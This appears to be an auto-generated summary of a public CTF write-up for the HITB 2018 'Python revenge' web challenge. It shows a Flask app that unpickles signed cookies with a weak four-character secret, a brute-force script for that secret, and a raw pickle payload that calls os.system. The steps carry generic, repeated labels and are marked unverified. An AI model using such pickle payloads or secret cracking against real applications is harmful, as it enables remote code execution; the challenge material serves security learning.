# Python revenge (Web)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6099BEF7F0E3D754`
> Repository: p4-team/ctf
> Original path: 2018-04-11-hitb-quals/web_python/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-04-11-hitb-quals/web_python/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** 2018 04 11 Hitb Quals
**Difficulty:** 

## Description

Public 2018 04 11 hitb quals write-up for Python revenge (Web).

## Concept

Public 2018 04 11 hitb quals write-up for Python revenge (Web).

## Objective

Reproduce the documented solution for Python revenge (Web) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
location = b64e(pickle.dumps(location))
cookie = make_cookie(location, cookie_secret)
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
def loads(strs):
    reload(pickle)
    files = StringIO(strs)
    unpkler = pickle.Unpickler(files)
    unpkler.dispatch[pickle.REDUCE] = _hook_call(
        unpkler.dispatch[pickle.REDUCE])
    return unpkler.load()
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
cos
system
(S'ls -la'
tR.

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```python
def getlocation():
    cookie = request.cookies.get('location')
    if not cookie:
        return ''
    (digest, location) = cookie.split("!")
    if not safe_str_cmp(calc_digest(location, cookie_secret), digest):
        flash("Hey! This is not a valid cookie! Leave me alone.")
        return False
    location = loads(b64d(location))
    return location

def make_cookie(location, secret):
    return "%s!%s" % (calc_digest(location, secret), location)

def calc_digest(location, secret):
    return sha256("%s%s" % (location, secret)).hexdigest()
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```python
if not os.path.exists('.secret'):
    with open(".secret", "w") as f:
        secret = ''.join(random.choice(string.ascii_letters + string.digits)
                         for x in range(4))
        f.write(secret)
with open(".secret", "r") as f:
    cookie_secret = f.read().strip()
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```python
def break_cookie():
    data = 'd7e3bd07f7ae389f07abe89d199ebae1e1e67b4479a98870ee5a3c4fe0f56237!VjErMQpwMAou'
    (hash, msg) = data.split("!")
    for c in itertools.product(string.ascii_letters + string.digits, repeat=4):
        if hashlib.sha256("%s%s" % (msg, "".join(c))).hexdigest() == hash:
            print("".join(c))

break_cookie()
```

## Source

- Repository: `p4-team/ctf`
- Path: `2018-04-11-hitb-quals/web_python/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-04-11-hitb-quals/web_python/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
